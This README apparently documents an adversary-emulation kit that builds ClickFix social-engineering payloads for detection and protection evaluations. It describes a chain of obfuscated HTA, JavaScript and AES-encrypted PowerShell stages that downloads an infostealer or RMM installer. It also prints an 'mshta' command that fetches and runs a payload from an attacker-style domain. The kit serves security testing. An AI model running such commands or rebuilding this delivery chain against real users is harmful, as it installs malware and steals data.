# ClickFix Initial Access

The resources in this directory provide a collection of resources to generate the scripts and payloads executed by the ClickFix initial access workflow, which tricks users into running malicious commands that will download and execute additional malware.<sup>[1](https://www.sophos.com/en-us/blog/i-am-not-a-robot-clickfix-used-to-deploy-stealc-and-qilin),[2](https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector/),[3](https://blog.qualys.com/vulnerabilities-threat-research/2024/10/20/unmasking-lumma-stealer-analyzing-deceptive-tactics-with-fake-captcha),[4](https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/),[5](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/)</sup>. While the ClickFix handler in the Evals C2 server handles the web-based components, this directory focuses on the host-based elements that are executed: PowerShell scripts and `mshta` payload.

## Detections
When the victim user falls for the ClickFix lure, they execute the following command:
```
mshta https://ingensolutionscorp.com/files/sh2cu28aj
```

This command executes `mshta.exe`, which downloads and executes `sh2cu28aj`, a payload built via [GitHub CI/CD workflow](../../.github/workflows/clickfix.yml) by appending malicious HTA content to legitimate binary `C:\Windows\System32\mrinfo.exe` (the binary is taken from the Windows Github runner machine, so the hash may vary depending on the build environment).<sup>[2](https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector/),[3](https://blog.qualys.com/vulnerabilities-threat-research/2024/10/20/unmasking-lumma-stealer-analyzing-deceptive-tactics-with-fake-captcha),[4](https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/)</sup>

When `mshta.exe` executes the payload, it will automatically ignore the legitimate PE file and go straight to executing the malicious HTA content at the end of the blob. The HTA content is derived from the `template.hta` template file and executes malicious obfuscated JavaScript. The obfuscated JavaScript executes a PowerShell command via `powershell.exe -w 1 -ep Unrestricted -nop '...'`.<sup>[2](https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector/),[3](https://blog.qualys.com/vulnerabilities-threat-research/2024/10/20/unmasking-lumma-stealer-analyzing-deceptive-tactics-with-fake-captcha),[4](https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/)</sup>

The initially executed obfuscated PowerShell script is derived from `encrypted_runner_template.ps1` and AES-decrypts and executes an embedded PowerShell script. This embedded PowerShell script (obfuscated and derived from `runner.ps1`), performs the following:<sup>[3](https://blog.qualys.com/vulnerabilities-threat-research/2024/10/20/unmasking-lumma-stealer-analyzing-deceptive-tactics-with-fake-captcha)</sup>
- Checks if the malicious archive `X12.zip` exists in the user's current temp directory. If it already exists, it will skip the download step and go straight to extracting and executing the payload.
- If the archive does not exist, the script will download it from `hXXps://ingensolutionscorp[.]com/files/X12.zip` and save it to the user's temp directory.
- Once the archive is on disk, the script will extract it to the user's temp directory and execute the final payload in the extracted contents.

For the detections scenario, the final payload stored in `X12.zip` is the Lumma Infostealer installer `PartyStopped.exe`.

## Protections
When the victim user falls for the ClickFix lure, they execute a PowerShell command that downloads and executes an obfuscated PowerShell script from attacker-controlled infrastructure (note that the command directly executes PowerShell rather than downloading and executing an intermediate payload via `mshta.exe` like in the detections scenario). This PowerShell script is derived from `test1/encrypted_runner_template.ps1` and does the same activity as the detections variant `encrypted_runner_template.ps1` in terms of decrypting and executing an embedded AES-encrypted PowerShell script. The embedded script (obfuscated and derived from `test1/runner.ps1`) functions exactly the same as the detections variant `runner.ps1`, with the only difference between the payload zip file name and contents - the protections zip file is `tmgr.zip` and contains an RMM agent installer (`taskmanager.exe`) rather than an infostealer installer.<sup>[2](https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector/),[3](https://blog.qualys.com/vulnerabilities-threat-research/2024/10/20/unmasking-lumma-stealer-analyzing-deceptive-tactics-with-fake-captcha),[4](https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/)</sup>

## Components

- `encrypted_runner_template.ps1`: PowerShell template script that gets obfuscated and its placeholders populated by `packager.ps1` during the CI/CD workflow. Used in the detections scenario to decrypt and execute an embedded PowerShell script.
- `packager.ps1`: PowerShell script used by the [ClickFix GitHub CI/CD workflow](../../.github/workflows/clickfix.yml) to do the following:
  - Obfuscate the `runner.ps1` script for detections/protections and encrypt it using AES-CBC (256-bit) with a randomly generated key and IV.
  - Embed the encrypted runner script into `encrypted_runner_template.ps1` and obfuscate it.
  - (Detections-only) generate obfuscated JavaScript using the obfuscated `encrypted_runner_template.ps1` contents and embed the HTA template with the obfuscated JavaScript.
  - (Detections-only) append the packaged HTA content to the legitimate binary `C:\Windows\System32\mrinfo.exe`
- `runner.ps1`: PowerShell template script that gets obfuscated and encrypted by `packager.ps1` during the CI/CD workflow. The encrypted version will be embedded into the corresponding `encrypted_runner_template.ps1` template before further obfuscation and packaging. This script is used in the detections scenario to download a zip payload, extract it, and execute the extracted executable.
- `template.hta`: template HTA file that will be populated with malicious JavaScript by `packager.ps1` during the CI/CD workflow. The HTA contents will be appended to a legitimate binary and executed by `mshta.exe` when the victim user falls for the ClickFix lure.
- `test1/encrypted_runner_template.ps1`: protections test variant of `encrypted_runner_template.ps1`
- `test1/runner.ps1`: protections test variant of `runner.ps1`

## Troubleshooting
If the final payload was not executed during ClickFix workflow execution, check the following:
- Confirm via the C2 server ClickFix handler logs that a user session was generated for the ClickFix workflow
- Confirm via the C2 server ClickFix handler logs that the additional ClickFix payloads/scripts were downloaded
  - file `sh2cu28aj` for detections, `28173` for protections
- Confirm via the C2 server `simplefileserver` logs that `X12.zip` (or `tmgr.zip` for Protections) was downloaded
- Confirm that `X12.zip` (or `tmgr.zip` for Protections) was saved to disk in the target user's temp directory.
- Confirm that the zip archive contents were extracted to the target user's temp directory. For the detections scenario, you should see `PartyStopped.exe`. For the protections scenario, you should see `taskmanager.exe`

## CTI
1. https://www.sophos.com/en-us/blog/i-am-not-a-robot-clickfix-used-to-deploy-stealc-and-qilin
2. https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector/
3. https://blog.qualys.com/vulnerabilities-threat-research/2024/10/20/unmasking-lumma-stealer-analyzing-deceptive-tactics-with-fake-captcha
4. https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
5. https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/
